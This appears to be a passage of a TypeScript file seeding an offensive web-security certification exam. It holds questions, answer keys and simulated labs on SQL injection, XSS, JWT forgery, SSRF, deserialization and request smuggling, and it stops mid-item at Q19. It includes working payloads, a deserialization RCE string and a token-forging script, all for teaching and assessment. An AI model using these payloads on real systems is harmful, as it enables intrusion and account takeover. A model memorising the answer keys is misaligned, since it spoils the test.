import type { ExamSeed } from "./types";

/**
 * RED-201 — Advanced Web Attacker & Bounty Hunter Certification.
 * 64 MCQ + 12 multi + 14 scenario + 10 practical labs = 100 questions, 1340 points.
 * OSWE / bounty-elite grade web exploitation across ten domains.
 */
export const EXAM_RED201: ExamSeed = {
  slug: "red-201",
  name: "Advanced Web Attacker & Bounty Hunter Exam",
  cert: "RED Certified Advanced Web Attacker",
  level: "insane",
  brief:
    "The advanced application-offense certification: white-box source audits, injection mastery, auth/session and JWT/OAuth attacks, SSRF, request smuggling, deserialization, business-logic abuse and API/CMS exploitation at OSWE and bounty-elite depth. The exam mixes knowledge questions, hands-on artifact-analysis scenarios and ten in-console practical labs where you exploit simulated environments to capture flags. Expect real code, real tool output and realistic engagement constraints throughout.",
  durationMin: 180,
  passPct: 70,
  xp: 1400,
  questions: [
    // ---- Q1 login injection vs application-side hash ----
    {
      idx: 1,
      type: "mcq",
      domain: "Injection Mastery",
      points: 10,
      prompt:
        "A login endpoint you are auditing builds its query by concatenation:\n\n" +
        "$q = \"SELECT id, role, pw_hash FROM users WHERE uname = '\" . $_POST['u'] . \"'\";\n" +
        "$row = $db->query($q)->fetch();\n" +
        "if ($row && password_verify($_POST['p'], $row['pw_hash'])) { grantSession($row); }\n\n" +
        "You submit u = admin'-- with an arbitrary password. What actually happens?",
      options: [
        "The query returns admin's row, but password_verify() compares your submitted password against admin's real bcrypt hash, so login fails — the injection controls which ROW is returned, not the application-side hash check.",
        "You are logged in as admin because the -- comments out the hash comparison along with the rest of the query.",
        "The query errors out because MySQL rejects SQL comments placed inside a string literal.",
        "password_verify() re-sanitizes the input string, so the injection never reaches the database at all.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "admin'-- closes the literal and comments out any trailing predicate, so the query happily returns the admin row. But this app fetches the hash and compares it in PHP — your guess must match admin's bcrypt hash to pass password_verify(). The right move is to pivot to data extraction (UNION, error-based, stacked) instead of chasing an auth bypass. This exact nuance is why identical payloads behave differently across apps: it all depends on WHERE the password check happens.",
      },
    },
    // ---- Q2 IMDSv2 behavior ----
    {
      idx: 2,
      type: "mcq",
      domain: "SSRF & Request Smuggling",
      points: 10,
      prompt:
        "During an AWS assessment you find an SSRF and request http://169.254.169.254/latest/meta-data/iam/security-credentials/. The response is now `401 - Unauthorized` instead of the role JSON you expected. What changed and why does it stop your primitive?",
      options: [
        "The instance runs IMDSv2: it demands a session token first obtained with PUT /latest/api/token and sent as X-aws-ec2-metadata-token, and by default it also rejects requests carrying an X-Forwarded-For header — a GET-only SSRF primitive can no longer read role credentials.",
        "The metadata service migrated to HTTPS only, and your SSRF target does not speak TLS.",
        "AWS now requires SigV4-signed requests against 169.254.169.254 with the instance profile ARN.",
        "The instance simply has no IAM role attached, so the path is empty.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "IMDSv2 is session-oriented: PUT /latest/api/token mints a short-lived token that must accompany every metadata read, and the default hop limit of 1 (plus the X-Forwarded-For rejection) blocks requests that traversed an application layer. SSRF primitives that can only issue GETs are stopped; an attacker needs a primitive that can send a PUT with headers to escape. Enforcing IMDSv2 (AmazonLinux 2 AMIs 2021+ and ECS/EC2 defaults) is the canonical metadata-attack mitigation.",
      },
    },
    // ---- Q3 UNION preconditions (multi) ----
    {
      idx: 3,
      type: "multi",
      domain: "Injection Mastery",
      points: 10,
      prompt:
        "You confirmed a string-concatenation SELECT and control one parameter landing in the WHERE clause. Which preconditions must hold before UNION-based data extraction can work? (Choose TWO.)",
      options: [
        "You can determine the exact column count of the original query — for example by incrementing ORDER BY n until the response errors.",
        "The database account must hold the FILE privilege for the UNION to be legal.",
        "The PHP/Java driver must permit stacked queries in the same call.",
        "At least one column of your injected SELECT is reflected in the application's response (directly or via an error).",
        "The target table must live in the same database/schema as the vulnerable query.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 3],
        explain:
          "UNION-based extraction needs (1) a matching column count — probed with ORDER BY n or UNION SELECT NULL,NULL,... — and (2) an output channel: some column of the forged result set must reach the response, or you are blind and should switch techniques. FILE privilege is only needed for load_file/INTO OUTFILE tricks; stacked queries are a separate technique entirely; and information_schema lets you read other schemas regardless of where the vulnerable query points.",
      },
    },
    // ---- Q4 node-serialize IIFE ----
    {
      idx: 4,
      type: "mcq",
      domain: "Deserialization",
      points: 10,
      prompt:
        "A Node.js service passes a cookie through unserialize() from the node-serialize package. You submit the classic payload:\n\n" +
        '{"rce":"_$$ND_FUNC$$_function (){require(\'child_process\').exec(\'id\')}()"}\n\n' +
        "Why does code execution happen at deserialization time?",
      options: [
        "node-serialize reconstructs the function by feeding the serialized body to eval/Function, and the trailing () immediately invokes the reconstructed closure — an IIFE that runs inside unserialize() (CVE-2017-5941).",
        "The JSON parser executes a hidden __proto__ setter that node-serialize registers on Object.",
        "child_process is pre-loaded and auto-executes for any string containing _$$ND_FUNC$_.",
        "The payload triggers a V8 JIT type confusion between closure and object shapes.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The _$$ND_FUNC$$_ marker tells node-serialize the value is a function body; it rebuilds it with eval, and the appended parentheses call it immediately during deserialization — no second request, no user interaction. CVE-2017-5941 is exactly this. The lesson generalizes: any serializer that can materialize executable code (functions, lambdas, expression trees) is an RCE primitive by construction, and the fix is to serialize data, never code.",
      },
    },
    // ---- Q5 PRACTICAL ShipYard debug console ----
    {
      idx: 5,
      type: "practical",
      domain: "Injection Mastery",
      points: 30,
      prompt: "PRACTICAL LAB — Audit the staging source drop, find the forgotten debug sink and prove command execution.",
      practical: {
        brief:
          "Nordwind Logistics runs their ShipYard booking app on a staging box, and the engagement grants you shell access to that host plus the application source drop. The app binds to localhost only, so your exploitation has to go through simulated curl calls against it. Somewhere in that source is a debug sink the developers forgot to strip.",
        task:
          "Enumerate the staging host, audit the source under /opt/shipyard to locate the hidden debug console, work out its invocation syntax from the config, and run a command through it to recover the environment-dumped flag.",
        format: "rtd{snake_case_words}",
        env: {
          host: "shipyard-stg",
          user: "recon",
          os: "Ubuntu 22.04 LTS",
          motd: "ShipYard staging — authorized assessment box (simulation)",
          files: {
            "/home/recon/notes.md":
              "# Nordwind Logistics - ShipYard booking app\n" +
              "Target: flask app, localhost only: http://127.0.0.1:8080\n" +
              "Source drop: /opt/shipyard (read access granted)\n" +
              "Goal: prove code execution via the forgotten debug sink.\n" +
              "Dev interview notes: \"the console accepts ?cmd= and ?token= params\".\n",
            "/home/recon/.bash_history":
              "curl http://127.0.0.1:8080/\n" +
              "curl http://127.0.0.1:8080/dev/console\n" +
              "cat /opt/shipyard/config.py\n",
            "/opt/shipyard/app.py":
              "from flask import Flask, request\n" +
              "import os\n" +
              "import config\n" +
              "\n" +
              "app = Flask(__name__)\n" +
              "\n" +
              "@app.route(\"/\")\n" +
              "def index():\n" +
              "    return \"<h1>ShipYard Booking</h1>\"\n" +
              "\n" +
              "# TODO: remove before the prod review\n" +
              "@app.route(\"/dev/console\")\n" +
              "def dev_console():\n" +
              "    if request.args.get(\"token\") != config.DEBUG_TOKEN:\n" +
              "        return \"console locked (403)\", 403\n" +
              "    return os.popen(request.args.get(\"cmd\", \"id\")).read()\n",
            "/opt/shipyard/config.py":
              "DEBUG = True\n" +
              "\n" +
              "# staging debug token - rotate before prod!\n" +
              "DEBUG_TOKEN = \"shipyard-stg-42\"\n" +
              "\n" +
              "# console syntax: /dev/console?cmd=<id|env|whoami>&token=<DEBUG_TOKEN>\n" +
              "ALLOWED_CMDS = (\"id\", \"env\", \"whoami\")\n",
            "/opt/shipyard/requirements.txt":
              "flask==2.0.1\ngunicorn==20.1.0\nrequests==2.25.1\n",
            "/opt/shipyard/wsgi.py":
              "from app import app\n\nif __name__ == \"__main__\":\n    app.run(host=\"127.0.0.1\", port=8080)\n",
            "/var/log/shipyard/access.log":
              "10.10.3.14 - - [02/Apr/2025:09:12:01] \"GET / HTTP/1.1\" 200 -\n" +
              "10.10.3.14 - - [02/Apr/2025:09:12:44] \"GET /dev/console HTTP/1.1\" 403 -\n" +
              "10.10.3.15 - - [02/Apr/2025:10:02:10] \"GET /dev/console?cmd=id&token=shipyard-stg-42 HTTP/1.1\" 200 -\n",
          },
          commands: {
            "curl http://127.0.0.1:8080/":
              "<h1>ShipYard Booking</h1><!-- dev console exists, see /opt/shipyard/config.py -->",
            "curl http://127.0.0.1:8080/dev/console": "console locked (403)",
            "curl http://127.0.0.1:8080/dev/console?cmd=id&token=shipyard-stg-42":
              "uid=33(www-data) gid=33(www-data) groups=33(www-data)",
            "curl http://127.0.0.1:8080/dev/console?cmd=env&token=shipyard-stg-42":
              "SHELL=/bin/sh\nPATH=/usr/local/bin:/usr/bin:/bin\nHOSTNAME=shipyard-stg\nFLASK_ENV=staging\nSHIPYARD_DEBUG_FLAG=rtd{dev_console_rce_via_source_audit}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{dev_console_rce_via_source_audit}"],
        explain:
          "Source audit beats blind fuzzing: app.py contains a /dev/console route that pipes the cmd parameter straight into os.popen(), gated only by a static DEBUG_TOKEN that lives in config.py — along with the exact query-string syntax. Once you curl the console with cmd=env and the token, the environment dump hands you the flag. In a real report this is a critical unauthenticated RCE with a one-line remediation: delete the route and never ship debug consoles.",
      },
    },
    // ---- Q6 JS string context breakout ----
    {
      idx: 6,
      type: "mcq",
      domain: "XSS & Client-Side Chains",
      points: 10,
      prompt:
        "Your input is reflected server-side inside a single-quoted JavaScript string:\n\n" +
        "<script>\n  var searchTerm = 'USER_INPUT';\n  document.querySelector('#out').textContent = searchTerm;\n</script>\n\n" +
        "Which payload escapes the JS string and executes alert(1)?",
      options: [
        "';alert(1);//",
        "\\\";alert(1);//",
        "\";alert(1);//",
        "<img src=x onerror=alert(1)>",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The single quote terminates the string literal, alert(1) runs as a statement, and // comments out the trailing quote so the line parses cleanly. The double quote does not close a single-quoted string, and the escaped quote leaves the backslash as a literal character inside the string. The img tag is inert here — inside a script block it is just characters in a string (and would only matter if you could break out of the script element itself, e.g. with </script>).",
      },
    },
    // ---- Q7 XSS controls (multi, ported + upgraded) ----
    {
      idx: 7,
      type: "multi",
      domain: "XSS & Client-Side Chains",
      points: 10,
      prompt:
        "You are writing remediation guidance for a reflected XSS finding. Which controls genuinely reduce the risk of the vulnerability being exploitable? (Choose THREE.)",
      options: [
        "Rotating the web server's TLS certificate quarterly to break attacker sessions.",
        "Context-aware output encoding: HTML-encode in body context, attribute-encode inside attributes, JSON/Unicode-escape into script blocks.",
        "A Content-Security-Policy built on nonces plus strict-dynamic so injected inline handlers and unauthorized script loads fail.",
        "Renaming the reflecting parameter from q to search so automated scanners miss it.",
        "Trusted Types enforcement, so DOM sinks like innerHTML only accept values passed through a policy function.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 4],
        explain:
          "Encoding at the right context is the primary fix, CSP with nonces + strict-dynamic is the accepted defense-in-depth layer, and Trusted Types closes DOM-based sinks that output encoding cannot reach. Certificate rotation, parameter renaming and similar obscurity have zero effect on whether attacker script executes — they only change who notices it. Ported forward from the earlier RED-201 syllabus with Trusted Types added: the modern trio.",
      },
    },
    // ---- Q8 JWK header injection ----
    {
      idx: 8,
      type: "mcq",
      domain: "JWT / OAuth / SSO",
      points: 10,
      prompt:
        "A token verifier does this:\n\n" +
        "const { header } = jwt.decode(token, { complete: true });\n" +
        "const key = header.jwk ? createKey(header.jwk) : config.publicKey;\n" +
        "return jwt.verify(token, key);\n\n" +
        "What is the impact of trusting the jwk header parameter?",
      options: [
        "Full forgery: an attacker generates their own key pair, embeds the public half as jwk in the JOSE header, and signs tokens with their private key — the verifier validates attacker tokens as if they came from the real issuer (the CVE-2018-0114 node-jose pattern).",
        "Denial of service only: malformed embedded keys crash the verification routine.",
        "Nothing exploitable, because the JOSE header is covered by the signature, so tampering with it invalidates the token.",
        "It leaks the server's private key through the token header back to the client.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The signature covers the header — but that is useless when the attacker signs the header themselves: they control both the embedded key and the signature, so the token verifies perfectly against a key the verifier was told to trust. This is CVE-2018-0114 against node-jose, and the same design error recurs in many JWT libraries. Keys must be resolved from server-side configuration (or a pinned JWKS by issuer and kid), never from the token itself.",
      },
    },
    // ---- Q9 SCENARIO ORDER BY injection ----
    {
      idx: 9,
      type: "scenario",
      domain: "Injection Mastery",
      points: 20,
      prompt: "HANDS-ON — Classify the exploitable technique for an ORDER BY injection.",
      scenario: {
        brief:
          "The product listing of a synthetic shop lets you pick the sort column. The backend concatenates your value directly into the ORDER BY clause of a three-column SELECT, and you have already watched your first attempt fail with the raw SQL error below.",
        artifacts: [
          {
            name: "products.php (handler excerpt)",
            body:
              "$sort = $_GET['sort'];\n" +
              "$q = \"SELECT name, price, stock FROM products ORDER BY \" . $sort;\n" +
              "foreach ($db->query($q) as $row) { renderRow($row); }",
          },
          {
            name: "your failed attempt (request + response)",
            body:
              "GET /products?sort=name%20UNION%20SELECT%20user,password%20FROM%20users--\n\n" +
              "500 - SQLSTATE[HY000]: General error: 1st ORDER BY term out of range - \n" +
              "should be between 1 and 3 (near \"UNION\")",
          },
          {
            name: "notes",
            body:
              "- response always renders all rows, order changes with ?sort=\n" +
              "- driver: PDO query() (no stacked statements)\n- DBMS: SQLite",
          },
        ],
        task:
          "Given that UNION and stacked queries are both dead ends here, which technique reliably extracts data from this injection point, and why does it work where UNION failed?",
        format: "Pick the option that names the technique AND the correct mechanism.",
      },
      options: [
        "Blind boolean ordering: ORDER BY (CASE WHEN (SUBSTR((SELECT password FROM users LIMIT 1),1,1)='a') THEN name ELSE price END) — the CASE is a legal ORDER BY expression and the row order in the response leaks one bit per request.",
        "UNION with INTO OUTFILE — write a webshell to /var/www and skip extraction entirely; the ORDER BY error was only about term range.",
        "Stacked queries via ; ATTACH DATABASE — PDO silently allows multiple statements when errors are displayed.",
        "Time-based SLEEP() only — ORDER BY clauses can never influence row order, so timing is the sole channel.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A compound SELECT requires the ORDER BY at the END, so appending UNION after ORDER BY is a syntax error — the out-of-range message confirms the parser choked on it. But ORDER BY accepts any expression, and a CASE over a subquery changes which column drives the sort: observe the row order and you get a boolean oracle, one character per guess. SQLite/MySQL both allow this. PDO's query() does not run stacked statements, so ATTACH-style tricks are out.",
      },
    },
    // ---- Q10 GraphQL aliasing rate-limit bypass ----
    {
      idx: 10,
      type: "mcq",
      domain: "API Security",
      points: 10,
      prompt:
        "A login rate limit of 5 requests/minute is enforced at the API gateway by counting HTTP requests per source IP. The SPA sends everything to POST /graphql. How does an attacker run hundreds of password guesses per minute anyway?",
      options: [
        "One mutation carrying hundreds of aliases — a1: login(...), a2: login(...), a3: login(...) — executes as a single HTTP request, so the per-request rate limit never trips while the resolver runs each attempt.",
        "Rotating the User-Agent header, since the gateway keys limits on the UA string.",
        "Switching to GET /graphql?query=... because cached responses are exempt from rate limits by convention.",
        "Using HTTP/2 multiplexing — the gateway counts streams and frames separately from requests.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Aliases let one GraphQL document invoke the same field repeatedly with different arguments — the gateway sees one request, the server executes N logins. This is the classic GraphQL batching attack against naive rate limiting, and the fix is cost-based limiting (complexity/depth analysis per request), per-account throttling inside resolvers, or persisted queries. Header rotation and GET tricks are folklore; HTTP/2 multiplexing still shows as discrete requests to the gateway.",
      },
    },
    // ---- Q11 login timing enumeration ----
    {
      idx: 11,
      type: "mcq",
      domain: "Authentication & Session Attacks",
      points: 10,
      prompt:
        "You are timing a login endpoint:\n\n" +
        "u = db.users.find_one({\"email\": req[\"email\"]})\n" +
        "if u is not None:\n" +
        "    ok = bcrypt.checkpw(req[\"password\"].encode(), u[\"hash\"])   # ~100 ms\n" +
        "if u is not None and ok:\n" +
        "    return session(u)\n" +
        "return {\"error\": \"invalid credentials\"}, 401\n\n" +
        "What side channel does this code expose?",
      options: [
        "Valid email addresses take ~100 ms longer to fail because bcrypt only runs when the user exists — a statistical timing oracle for account enumeration; the fix is checking against a dummy hash for unknown users.",
        "None — both paths return the same 401 body and the same headers.",
        "The 401 is emitted before the database query for unknown users, leaking through the DNS resolver.",
        "Response length differs because a stack trace is appended for existing users.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "bcrypt costs roughly a hundred milliseconds; skipping it for unknown users makes the error path measurably faster. Collect enough samples per address and the bimodal distribution separates valid from invalid accounts even over noisy networks. The canonical fix is to always run one hash comparison — a dummy hash for unknown users — so both paths cost the same. Generic error messages alone never fix timing leaks.",
      },
    },
    // ---- Q12 Drupalgeddon2 root cause ----
    {
      idx: 12,
      type: "mcq",
      domain: "CMS & Framework Exploitation",
      points: 10,
      prompt:
        "An engagement targets a Drupal 8.5.0 site (CVE-2018-7600, Drupalgeddon2). What is the actual root cause that turns form submissions into pre-auth RCE?",
      options: [
        "Form API input is not filtered for render-array syntax, so attacker-supplied properties like #lazy_builder and #pre_render survive into Drupal's render pipeline and get executed as callable arrays.",
        "An unauthenticated SQL injection in the menu router lets attackers INSERT into the users table.",
        "A stored XSS in the site installer escalates to RCE through the database credentials page.",
        "An unsafe file upload in the image toolkit accepts .php extensions.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Drupal's render arrays are data structures whose #prefixed keys are semantically code: #lazy_builder, #pre_render and friends point at callables. Form values are user data, and when they flow unfiltered into render arrays (as they could via multiple endpoints in Drupal < 7.58/8.5.1), the attacker gets to choose which callables the pipeline invokes — hence RCE without authentication. The fix was filtering user input for render-array keys. Pure injection flaws (SQLi/upload) were not involved at all.",
      },
    },
    // ---- Q13 SSRF mitigations (multi) ----
    {
      idx: 13,
      type: "multi",
      domain: "SSRF & Request Smuggling",
      points: 10,
      prompt:
        "Your team is reviewing a proposed SSRF hardening change for an AWS deployment that fetches user-supplied URLs. Which measures genuinely stop the fetch from reaching the instance metadata service? (Choose THREE.)",
      options: [
        "Enforcing IMDSv2 on every instance — token via PUT, hop limit 1, X-Forwarded-For rejection.",
        "Validating the hostname in application code (resolve it, check the IP is not private) and then fetching it with the standard HTTP client.",
        "Routing all outbound fetches through a dedicated egress proxy that resolves DNS itself, re-validates the final IP on every connection and denies link-local and RFC1918 ranges.",
        "Blocklisting the literal string 169.254.169.254 in submitted URLs.",
        "Network-level egress filtering: instances may only reach an allowlist of destinations, and 169.254.0.0/16 is denied at routing.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "IMDSv2 removes the read primitive, an egress-aware proxy closes rebinding and redirect tricks by validating every connection, and routing-level denial is the outer wall. Application-side check-then-fetch is a TOCTOU: DNS rebinding answers the second resolution with the metadata IP. Literal blocklists are trivially defeated by alternate encodings — 0xA9FEA9FE, 2852039166, [::ffff:169.254.169.254], or a 302 redirect from an allowed host.",
      },
    },
    // ---- Q14 nginx + php-fpm execution ----
    {
      idx: 14,
      type: "mcq",
      domain: "File Upload & Path Traversal",
      points: 10,
      prompt:
        "An app serves uploads with this nginx configuration (php.ini has cgi.fix_pathinfo=1):\n\n" +
        "location /uploads/ { root /var/www; }\n" +
        "location ~ \\.php$ { fastcgi_pass unix:/run/php/php8.1-fpm.sock; ... }\n\n" +
        "You can upload avatar.png (containing PHP code) but not .php files. Which request executes your upload?",
      options: [
        "GET /uploads/avatar.png/x.php — with cgi.fix_pathinfo=1, PHP-FPM resolves the script path to avatar.png and executes it, treating x.php as path_info.",
        "GET /uploads/avatar.png%2Ephp — URL-decoding happens after location matching, so it is served as a plain image.",
        "POST /uploads/avatar.png with Content-Type: application/x-httpd-php — nginx dispatches on request method and body type.",
        "GET /uploads/avatar.png?exec=php — query strings can trigger the PHP handler for any extension.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "This is the classic nginx + PHP-FPM path-info misconfiguration: the regex location matches the .php suffix of the request path, and with cgi.fix_pathinfo=1 (or a missing try_files/fastcgi_split_path_info guard) FPM walks backwards to the first existing file — avatar.png — and runs it as PHP. The mitigations are disabling fix_pathinfo, an explicit try_files $uri =404 in the PHP location, and storing uploads outside the executable webroot. The other three requests never reach the FPM handler at all.",
      },
    },
    // ---- Q15 PRACTICAL Helios JWT forge ----
    {
      idx: 15,
      type: "practical",
      domain: "JWT / OAuth / SSO",
      points: 30,
      prompt: "PRACTICAL LAB — Recover the HS256 signing secret from the deployment files and forge an admin token for the Helios SSO portal.",
      practical: {
        brief:
          "The Helios single sign-on stack for Nordwind's partner portal is deployed on this assessment box, and the QA tooling shipped with it is still present. The admin API at 127.0.0.1:8443 only accepts requests over localhost, so you will drive the whole chain with simulated curl and the bundled forgery helper. The signing secret never left the deployment environment — find it, forge, and collect the admin seal.",
        task:
          "Locate the deployment environment file holding the JWT secret, use the bundled forge.py helper to mint an admin token, then submit it to the admin API endpoint and recover the flag from the admin response.",
        format: "rtd{snake_case_words}",
        env: {
          host: "sso-edge",
          user: "auditor",
          os: "Ubuntu 22.04 LTS",
          motd: "Helios SSO edge node — authorized assessment (simulation)",
          files: {
            "/home/auditor/README.txt":
              "Helios SSO - partner portal assessment (authorized simulation).\n" +
              "\n" +
              "The portal admin API lives at http://127.0.0.1:8443/api/admin and\n" +
              "authenticates Bearer JWTs signed HS256 with a deployment secret.\n" +
              "\n" +
              "Recon so far:\n" +
              "  * the deployment env file on this box holds the signing secret\n" +
              "  * a forgery helper ships with the stack:\n" +
              "      python3 /opt/helios/tools/forge.py <secret> <role>\n" +
              "  * submit the forged token to the admin API with curl\n",
            "/home/auditor/sample_token.txt":
              "# captured partner token (normal user, sub=partner-9, role=user):\n" +
              "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJwYXJ0bmVyLTkiLCJyb2xlIjoidXNlciJ9.7kQmZv2LdR8pXsN4jW6bTc\n",
            "/opt/helios/.env":
              "DB_HOST=10.20.4.11\n" +
              "DB_USER=helios_app\n" +
              "JWT_SECRET=quasar-twilight-77\n" +
              "JWT_ALG=HS256\n" +
              "TOKEN_TTL=900\n",
            "/opt/helios/tools/forge.py":
              "#!/usr/bin/env python3\n" +
              "\"\"\"forge.py <secret> <role> - HS256 forgery helper used by QA.\"\"\"\n" +
              "import sys, hmac, hashlib, base64, json\n" +
              "\n" +
              "secret, role = sys.argv[1], sys.argv[2]\n" +
              "h = base64.urlsafe_b64encode(json.dumps({\"alg\":\"HS256\",\"typ\":\"JWT\"}).encode()).rstrip(b\"=\")\n" +
              "p = base64.urlsafe_b64encode(json.dumps({\"sub\":\"auditor\",\"role\":role}).encode()).rstrip(b\"=\")\n" +
              "sig = base64.urlsafe_b64encode(hmac.new(secret.encode(), h+b\".\"+p, hashlib.sha256).digest()).rstrip(b\"=\")\n" +
              "print((h+b\".\"+p+b\".\"+sig).decode())\n",
            "/opt/helios/deploy-log.txt":
              "2024-11-02 rotated JWT_SECRET (old: orion-sunset-05, revoked)\n" +
              "2025-01-17 QA forge helper installed for staging token tests\n" +
              "2025-02-03 reminder: NEVER ship .env inside the container image\n",
          },
          commands: {
            "python3 /opt/helios/tools/forge.py":
              "[*] loading secret from argv[1]\n" +
              "[*] claims: {\"sub\":\"auditor\",\"role\":\"admin\"}\n" +
              "[+] forged HS256 token:\n" +
              "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdWRpdG9yIiwicm9sZSI6ImFkbWluIn0.Ks7VvQ9pZmR2tW8yL4hDua\n" +
              "[+] verify: curl http://127.0.0.1:8443/api/admin -H 'Authorization: Bearer <token>'",
            "curl http://127.0.0.1:8443/api/admin":
              "{\"error\":\"missing or invalid bearer token\"}",
            "curl http://127.0.0.1:8443/api/admin -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdWRpdG9yIiwicm9sZSI6ImFkbWluIn0.Ks7VvQ9pZmR2tW8yL4hDua'":
              "{\"ok\":true,\"role\":\"admin\",\"note\":\"admin seal: rtd{forged_hs256_admin_from_env_secret}\"}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{forged_hs256_admin_from_env_secret}"],
        explain:
          "The chain is pure credential hygiene: .env shipped inside the image exposes JWT_SECRET=quasar-twilight-77, the bundled QA helper forges a valid HS256 token for role=admin, and the admin API trusts the claims because the signature matches. Symmetric signing secrets must be treated as live credentials — rotate them, keep them out of artifacts, and prefer asymmetric signing so services only ever hold public keys. Deploy logs even confirmed the old secret's rotation but the current one was still sitting on disk.",
      },
    },
    // ---- Q16 client-controlled total ----
    {
      idx: 16,
      type: "mcq",
      domain: "Business Logic Abuse",
      points: 10,
      prompt:
        "A checkout endpoint you are testing does this:\n\n" +
        "// POST /api/checkout\n" +
        "const { items, total } = req.body;      // client-computed total\n" +
        "await charge(req.user, total);\n" +
        "await Orders.create({ user: req.user.id, items });\n\n" +
        "What is the most direct abuse?",
      options: [
        "Send items=[iPhone 15 Pro] with total=1 — the server never recomputes the price from the item list, so it charges 1 (cent/unit) for real merchandise that still ships.",
        "Replay the identical request twice with the same idempotency key to receive the goods twice.",
        "SQL injection through the items array into the Orders.create call.",
        "Overwrite req.user with another user's ID to shop on their card.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The server trusts a price that arrived from the client — the canonical business-logic flaw. Any cart total must be recomputed server-side from authoritative item records before charging. Idempotency keys prevent double-processing (so replay with the SAME key is the intended safe behavior), the ORM parameterizes the insert, and req.user comes from the verified token, not the body. Only the total is attacker-controlled gold.",
      },
    },
    // ---- Q17 GraphQL hardening (multi) ----
    {
      idx: 17,
      type: "multi",
      domain: "API Security",
      points: 10,
      prompt:
        "Which production hardening steps genuinely shrink a GraphQL API's attack surface? (Choose THREE.)",
      options: [
        "Disabling introspection and treating the schema as hidden from attackers.",
        "Per-field authorization tied to the caller's identity and role, instead of one coarse check at the resolver entry.",
        "Serving every query over GET with a cache key so scrapers and attackers hit the CDN.",
        "Query depth and complexity limits with cost-based rejection of abusive documents.",
        "An allowlist of persisted queries in production, so arbitrary query documents are rejected.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "Per-field authz stops the hidden-field harvest, depth/complexity limits kill nested DoS and expensive queries, and persisted queries remove arbitrary-document execution. Disabling introspection alone is comfort, not security: field suggestions, leaked client queries and wordlists still map the schema. GET transport actively hurts — queries land in logs, referrers and browser history, and GET endpoints invite CSRF-style abuse.",
      },
    },
    // ---- Q18 DNS rebinding TOCTOU ----
    {
      idx: 18,
      type: "mcq",
      domain: "SSRF & Request Smuggling",
      points: 10,
      prompt:
        "An application guards its URL fetcher like this:\n\n" +
        "def safe_fetch(url):\n" +
        "    ip = socket.gethostbyname(urlparse(url).hostname)\n" +
        "    if ipaddress.ip_address(ip).is_private:\n" +
        "        raise Forbidden(ip)\n" +
        "    return requests.get(url).text\n\n" +
        "You control a DNS zone, rebinder.example, whose A record alternates between 1.2.3.4 and 169.254.169.254 with TTL 0. Why does the guard fail?",
      options: [
        "Two independent resolutions: the guard resolves once, the HTTP client resolves again — a rebinding DNS server answers the second query with the metadata IP, so validation and fetch race each other (a TOCTOU flaw).",
        "Python's requests library ignores DNS answers that point at private ranges and retries until it gets a public one.",
        "The bug only manifests with IPv6-mapped addresses, which is_private mishandles.",
        "gethostbyname caches the first answer process-wide, so only the first request is ever validated.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Validation and use are two different lookups, and the attacker's authoritative DNS can answer each differently — check passes on the public IP, fetch happens on the private one. This is the classic rebinding TOCTOU. The only robust fixes fetch through a pinned, validated connection: an egress proxy that resolves once and connects to exactly the IP it validated, or pinning the resolved IP for the request lifetime. Every check-then-fetch pattern in application code is rebindable by design.",
      },
    },
    // ---- Q19 SCENARIO CL.TE desync classification ----
    {
      idx: 19,
      type: "scenario",
      domain: "SSRF & Request Smuggling",
      points: 20,
      prompt: "HANDS-ON — Classify the request smuggling variant from raw probe evidence.",
      scenario: {
        brief:
          "You are testing a two-tier deployment (edge proxy in front of an application server) for HTTP request smuggling. You sent one crafted probe and observed a suspicious effect on the very next request that reused the backend connection. Classify the desync and justify it from the artifacts.",
        artifacts: [
          {
            name: "your probe (raw request)",
            body:
              "POST / HTTP/1.1\n" +
              "Host: shop.nordwind.example\n" +
              "Content-Type: application/x-www-form-urlencoded\n" +
              "Content-Length: 6\n" +
              "Transfer-Encoding: chunked\n" +
              "\n" +
              "0\r\n\r\nX",
          },
          {
            name: "the next victim request + outcome",
            body:
              "GET / HTTP/1.1\n" +
              "Host: shop.nordwind.example\n" +
              "\n" +
              "→ 400 Bad Request: unknown method \"XGET\"",
          },
          {
            name: "deployment notes",
            body:
              "edge: nginx (keeps HTTP/1.1 keepalive to upstream)\n" +
              "app: custom Go HTTP server (experimental chunked support, TE-preferring)",
          },
        ],
        task:
          "Which smuggling class does this evidence demonstrate, and what exactly happened to the victim's GET request?",
        format: "Pick the option that names the class AND the correct mechanism.",
      },
      options: [
        "CL.TE — the edge framed the body by Content-Length (6 bytes, ending after the X), the backend honored the chunked terminator (0\\r\\n\\r\\n) and left the surplus X as the prefix of the next request on the shared connection, corrupting the victim's GET into XGET.",
        "TE.CL — the edge honored the chunked encoding while the backend used Content-Length, so the victim's request was swallowed inside the chunked body.",
        "TE.TE — both servers processed Transfer-Encoding but disagreed about an obfuscated duplicate header.",
        "Not a desync — the 400 is the backend rejecting the smuggled X- header that the edge forwarded.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
